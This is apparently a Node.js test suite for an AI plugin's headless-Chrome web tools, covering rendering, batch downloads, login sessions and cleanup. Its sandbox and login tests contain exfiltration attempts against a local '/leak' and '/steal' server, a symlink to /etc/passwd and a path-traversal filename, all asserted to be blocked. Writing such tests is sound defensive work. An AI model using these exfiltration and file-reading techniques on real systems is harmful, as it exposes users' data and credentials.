// Tests with a real Chrome (headless, local pages only). Skipped without Chrome.
import { test, describe, before, after } from "node:test";
import assert from "node:assert/strict";
import { spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { startMockGateway } from "../fixtures/mock-gateway.mjs";

const HOME = fs.realpathSync.native(fs.mkdtempSync("/tmp/qwen-br-"));
Object.assign(process.env, { QWEN_PLUGIN_HOME: HOME, QWEN_WEB_TEST_ALLOW_LOOPBACK: "1", QWEN_PLUGIN_NO_GUI: "1", QWEN_GATEWAY_API_KEY: "test-key" });
delete process.env.QWEN_PLUGIN_DEPTH;
const src = (p) => import(`../../plugins/qwen/src/${p}`);
const { Chrome, findChrome } = await src("web/chrome.mjs");
const L = await src("web/login-browser.mjs");
const { createWebTools } = await src("web/tools.mjs");
const skip = findChrome() ? false : "Chrome not available";
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const chromesIn = (dir) => spawnSync("ps", ["-A", "-o", "pid=,command="], { encoding: "utf8" }).stdout.split("\n").filter((l) => l.includes(`--user-data-dir=${dir}`)).length;
const listen = (h) => new Promise((r) => { const s = http.createServer(h); s.listen(0, "127.0.0.1", () => r(s)); });
const close = (s) => { s.closeAllConnections(); s.close(); };

describe("separate Chrome", { skip }, () => {
  let site, base, other, otherBase, hits;
  before(async () => {
    hits = [];
    other = await listen((q, r) => { hits.push(`OTHER ${q.url} ${q.headers.cookie ?? ""}`); r.writeHead(200, { "content-type": q.url.endsWith(".png") ? "image/png" : "text/html" }).end("other-site-content"); });
    otherBase = `http://localhost:${other.address().port}`;
    site = await listen((q, r) => {
      hits.push(`${q.method} ${q.url}`);
      const html = (b, h = {}) => r.writeHead(200, { "content-type": "text/html", ...h }).end(b);
      if (q.url === "/js") return html(`<title>JS</title><style>.hero{background:url(/hero.png)}</style><body><script>setTimeout(()=>{document.body.innerHTML='<div class="hero">made by script</div><img src="/pic.png" alt="pic">'},200)</script>`);
      if (q.url === "/to-other") return r.writeHead(302, { location: `${otherBase}/landing` }).end();
      if (q.url === "/start") return r.writeHead(302, { "set-cookie": "sid=TOPSECRET; HttpOnly; Path=/", location: "/home" }).end();
      if (!/sid=TOPSECRET/.test(q.headers.cookie ?? "")) return r.writeHead(403).end("login first");
      if (q.url === "/home") return html(`<h1>Members</h1><img src="/private.png" alt="private"><img src="${otherBase}/cdn.png" alt="cdn"><a href="/album">album</a><a href="/to-other">out</a><a href="/logout">bye</a><a href="/x?id=9">Delete account</a><a href="${otherBase}/steal">ext</a>`);
      if (q.url.endsWith(".png")) return r.writeHead(200, { "content-type": "image/png" }).end(Buffer.alloc(2e6, 5));
      html("<p>album page</p>");
    });
    base = `http://127.0.0.1:${site.address().port}`;
  });
  after(async () => {
    await L.closeLogins();
    close(site);
    close(other);
    fs.rmSync(HOME, { recursive: true, force: true });
  });
  const open = (session, confirm = () => "ok") => L.openLogin({ url: `${base}/start`, session, confirm });

  test("pages made by JavaScript are rendered automatically; nothing is left behind", async () => {
    const dir = fs.mkdtempSync(path.join(HOME, "dl-"));
    const before = fs.readdirSync(os.tmpdir()).filter((n) => n.startsWith("qwen-chrome-")).length;
    const t = createWebTools({ dir, allowed: () => true });
    const out = await t.fetch_page({ url: `${base}/js` });
    assert.match(out, /made by script/);
    assert.match(out, /\/pic\.png \| alt: pic/);
    assert.match(out, /\/hero\.png \| alt: CSS background of/);
    await t.close();
    assert.equal(fs.readdirSync(os.tmpdir()).filter((n) => n.startsWith("qwen-chrome-")).length, before);
  });

  test("a rendered page cannot lead to this computer or the local network", async () => {
    const profile = fs.mkdtempSync(path.join(HOME, "p-"));
    const port = other.address().port;
    const c = await Chrome.launch({ profileDir: profile, headless: true, throwaway: true, allowed: (ip) => ip !== "127.0.0.1" && ip !== "::1" });
    try {
      hits.length = 0;
      await assert.rejects(c.readPage(`http://127.0.0.1:${port}/x`), /not a public/);
      await assert.rejects(c.readPage(`http://localhost:${port}/x`), /not a public/);
      assert.deepEqual(hits, [], "no request was sent");
    } finally { await c.close(); }
  });

  test("hundreds of files: the program builds the list and downloads it in batches", async () => {
    const N = 230;
    let running = 0, peak = 0;
    const cdn = await listen(async (q, r) => {
      if (q.url === "/manifest.json") return r.writeHead(200, { "content-type": "application/json" }).end(JSON.stringify({ pad: "x".repeat(300000), ids: Array.from({ length: N }, (_, i) => `id${i}`) }));
      peak = Math.max(peak, ++running);
      await sleep(5);
      running--;
      if (!/^\/a\/id\d+\.(png|mp3)$/.test(q.url) || (/\.png$/.test(q.url) && /id\d*7\./.test(q.url)) || /id5\./.test(q.url)) return r.writeHead(404).end();
      r.writeHead(200, { "content-type": q.url.endsWith("png") ? "image/png" : "audio/mpeg" }).end(q.url);
    });
    const url = `http://127.0.0.1:${cdn.address().port}`;
    const dir = fs.mkdtempSync(path.join(HOME, "dl-"));
    const t = createWebTools({ dir, allowed: () => true, limits: { listCallMs: 150 } });
    try {
      await t.download({ files: [{ url: `${url}/manifest.json` }] });
      const peek = await t.process_file({ file: "manifest.json", code: "return data" });
      assert.ok(peek.length < 5000 && /shortened; 30\d{4} characters/.test(peek), "a large result never floods the conversation");
      assert.equal(await t.process_file({ file: "manifest.json", code: "return data.ids.length" }), String(N));
      const made = await t.process_file({ file: "manifest.json", save_as: "assets", code: `return data.ids.map(i => ({ urls: ['${url}/a/' + i + '.png', '${url}/a/' + i + '.mp3'], filename: i }))` });
      assert.match(made, /Stored 230 entries as assets\.list\.json/);
      let out = "", calls = 0;
      do { out = await t.download({ list_file: "assets.list.json" }); calls++; } while (/Call download again/.test(out) && calls < 100);
      assert.ok(calls > 1, "continued over several calls");
      assert.match(out, /The list is finished/);
      const files = fs.readdirSync(dir);
      assert.equal(files.filter((f) => /^id\d+\.(png|mp3)$/.test(f)).length, N - 1);
      assert.ok(files.includes("id7.mp3") && files.includes("id8.png"), "second address used when the first fails");
      assert.ok(peak > 1 && peak <= 6, String(peak));
      // A resumed job starts a new tool server and only fetches what is missing.
      const again = createWebTools({ dir, allowed: () => true });
      assert.match(await again.download({ list_file: "assets.list.json" }), /229 already handled\. This call: 0 saved, 1 failed/);
      await again.close();
      const limited = createWebTools({ dir, allowed: () => true, limits: { jobFiles: 1 } });
      fs.writeFileSync(path.join(dir, "n.list.json"), JSON.stringify([`${url}/a/id900.png`, `${url}/a/id901.png`, `${url}/a/id902.png`]));
      assert.match(await limited.download({ list_file: "n.list.json" }), /Remaining: [12]\.[\s\S]*Stopped: limit of 1 files/);
    } finally { await t.close(); close(cdn); }
  });

  test("model scripts have no network, no files, and cannot run forever", async () => {
    const dir = fs.mkdtempSync(path.join(HOME, "dl-"));
    fs.writeFileSync(path.join(dir, "a.json"), "{}");
    fs.symlinkSync("/etc/passwd", path.join(dir, "link"));
    const t = createWebTools({ dir, allowed: () => true });
    const run = (code, file = "a.json") => t.process_file({ file, code });
    try {
      hits.length = 0;
      assert.equal(await run(`const u = "${otherBase}/leak"; const a = await fetch(u, { mode: "no-cors" }).then(() => "sent", () => "no"); const b = await new Promise(r => { const i = new Image(); i.onload = i.onerror = () => r("done"); i.src = u + "?img"; }); navigator.sendBeacon(u + "?b", "x"); let w = "no"; try { await new Promise((r, n) => { const s = new WebSocket(u.replace("http", "ws")); s.onopen = r; s.onerror = n; }); w = "sent"; } catch {} try { location.href = u + "?nav"; } catch {} return [a, w, typeof process, typeof require]`), '["no","no","undefined","undefined"]');
      await sleep(300);
      assert.deepEqual(hits, [], "nothing reached the server");
      await assert.rejects(run("return 1", "link"), /no such file/);
      await assert.rejects(run("return 1", "../../config.json"), /no such file/);
      await assert.rejects(run("while (true) {}"), /took longer than 10 seconds|script error/);
      await assert.rejects(run("return nope"), /nope is not defined/);
      assert.equal(await run("return 2"), "2", "still usable afterwards");
      await assert.rejects(t.process_file({ file: "a.json", code: "return ['/relative.png']", save_as: "x" }), /no full http/);
    } finally { await t.close(); }
  });

  test("login window: reads and downloads with the login, inside the site only, and never gives out the cookie", async () => {
    const { dir, reused } = await open("s1");
    assert.equal(reused, false);
    const out = fs.mkdtempSync(path.join(HOME, "dl-"));
    const t = createWebTools({ dir: out, login: dir, allowed: () => true });
    const seen = [];
    const call = async (f, a) => { const r = await t[f](a).catch((e) => `ERROR ${e.message}`); seen.push(r); return r; };

    assert.match(await call("fetch_page", { url: `${base}/album` }), /ERROR.*only the address given by the user and links found/);
    assert.match(await call("fetch_page", { url: `${base}/start` }), /Members[\s\S]*private\.png[\s\S]*cdn\.png/);
    assert.match(await call("fetch_page", { url: `${base}/album` }), /album page/);
    assert.match(await call("download", { files: [{ url: `${base}/private.png` }, { url: `${otherBase}/cdn.png` }] }), /Total: 2 saved, 0 failed/);
    assert.equal(fs.statSync(path.join(out, "private.png")).size, 2e6);
    assert.ok(hits.includes("OTHER /cdn.png "), "the other host gets no cookie");

    hits.length = 0;
    assert.match(await call("fetch_page", { url: `${otherBase}/steal` }), /ERROR only pages of 127\.0\.0\.1/);
    assert.match(await call("fetch_page", { url: `${base}/home?data=project-code` }), /ERROR.*links found/);
    assert.match(await call("fetch_page", { url: `${base}/logout` }), /ERROR.*looks like an action/);
    assert.match(await call("fetch_page", { url: `${base}/x?id=9` }), /ERROR.*looks like an action/);
    assert.match(await call("download", { files: [{ url: `${otherBase}/steal?d=1` }] }), /ERROR[\s\S]*only files found/);
    assert.deepEqual(hits, [], "refused requests never leave the computer");
    assert.match(await call("fetch_page", { url: `${base}/to-other` }), /ERROR the page leads away from/);
    assert.ok(!hits.some((h) => h.startsWith("OTHER")));
    assert.ok(!seen.join().includes("TOPSECRET"));
    assert.match(await call("download", { files: [{ url: `${base}/private.png` }] }), /saved private-2/);

    assert.equal((await open("s1", () => assert.fail("must not ask again"))).reused, true);
    assert.notEqual((await open("s2")).dir, dir, "another session has its own login");
    assert.equal(fs.statSync(dir).mode & 0o777, 0o700);

    const hook = spawn(process.execPath, ["plugins/qwen/scripts/session-end-hook.mjs"], { stdio: ["pipe", "ignore", "ignore"] });
    hook.stdin.end(JSON.stringify({ session_id: "s1" }));
    await new Promise((r) => hook.once("close", r));
    assert.ok(!fs.existsSync(dir), "deleted at session end");
    assert.equal(chromesIn(dir), 0);
    assert.match(await call("fetch_page", { url: `${base}/home` }), /ERROR the login window was closed/);
    assert.deepEqual(await L.closeLogins(), ["127.0.0.1"], "the other session was untouched");
  });

  test("cancelling the login, and a killed window process, leave nothing behind", async () => {
    let dir = "";
    await assert.rejects(open("s3", () => { dir = fs.readdirSync(path.join(HOME, "web")).map((n) => path.join(HOME, "web", n))[0]; return "cancelled"; }), /cancelled/);
    assert.ok(dir && !fs.existsSync(dir));

    ({ dir } = await open("s4"));
    const { process: p } = JSON.parse(fs.readFileSync(path.join(dir, "meta.json"), "utf8"));
    process.kill(p.pid, "SIGKILL");
    for (let i = 0; i < 50 && chromesIn(dir); i++) await sleep(100);
    assert.equal(chromesIn(dir), 0, "Chrome ends with its owner");
    L.sweepLogins();
    assert.ok(!fs.existsSync(dir), "the next use deletes the rest");
  });

  test("a whole download job with a login", { skip: spawnSync("claude", ["--version"]).status === 0 ? false : "claude CLI not available" }, async () => {
    const C = await src("config/config.mjs");
    const J = await src("jobs/launcher.mjs");
    const T = await src("commands/tasks.mjs");
    const gw = await startMockGateway({ apiKey: "test-key", scenario: { steps: [
      { tool: "mcp__web__fetch_page", input: { url: `${base}/start` } },
      { tool: "mcp__web__download", input: { page_url: `${base}/start`, all_images: true } },
      { text: "SUMMARY: done\nCHANGES:\n- private.png: x" },
    ] } });
    try {
      const c = C.defaultConfig();
      Object.assign(c.gateway, { baseUrl: gw.url, allowHttpLoopback: true });
      c.models.default = "qwen4:35b-a3b";
      C.saveGlobalConfig(c);
      const cwd = fs.mkdtempSync(path.join(HOME, "cwd-"));
      await assert.rejects(J.prepareJob({ kind: "task", task: "x", cwd, login: `${base}/start` }, { confirm: () => "ok" }), /only apply/);
      const job = await J.prepareJob({ kind: "download", task: "all images", cwd, out: "img", login: `${base}/start` }, { confirm: () => "ok" });
      J.spawnWorker(job.job_id);
      const r = JSON.parse(await T.waitAndRender(job.job_id, { waitSeconds: 90, json: true }));
      assert.equal(r.status, "completed", JSON.stringify(r));
      assert.deepEqual(r.downloads.files.map((f) => path.basename(f.path)).sort(), ["cdn.png", "private.png"]);
      assert.ok(fs.existsSync(path.join(cwd, "img/private.png")));
      assert.ok(!fs.existsSync(job.web_login.dir), "without a session the login is single-use");
      const all = fs.readdirSync(path.join(HOME, "jobs", job.job_id)).map((f) => fs.readFileSync(path.join(HOME, "jobs", job.job_id, f), "utf8")).join();
      assert.ok(!all.includes("TOPSECRET"));
    } finally { await gw.close(); }
  });
});
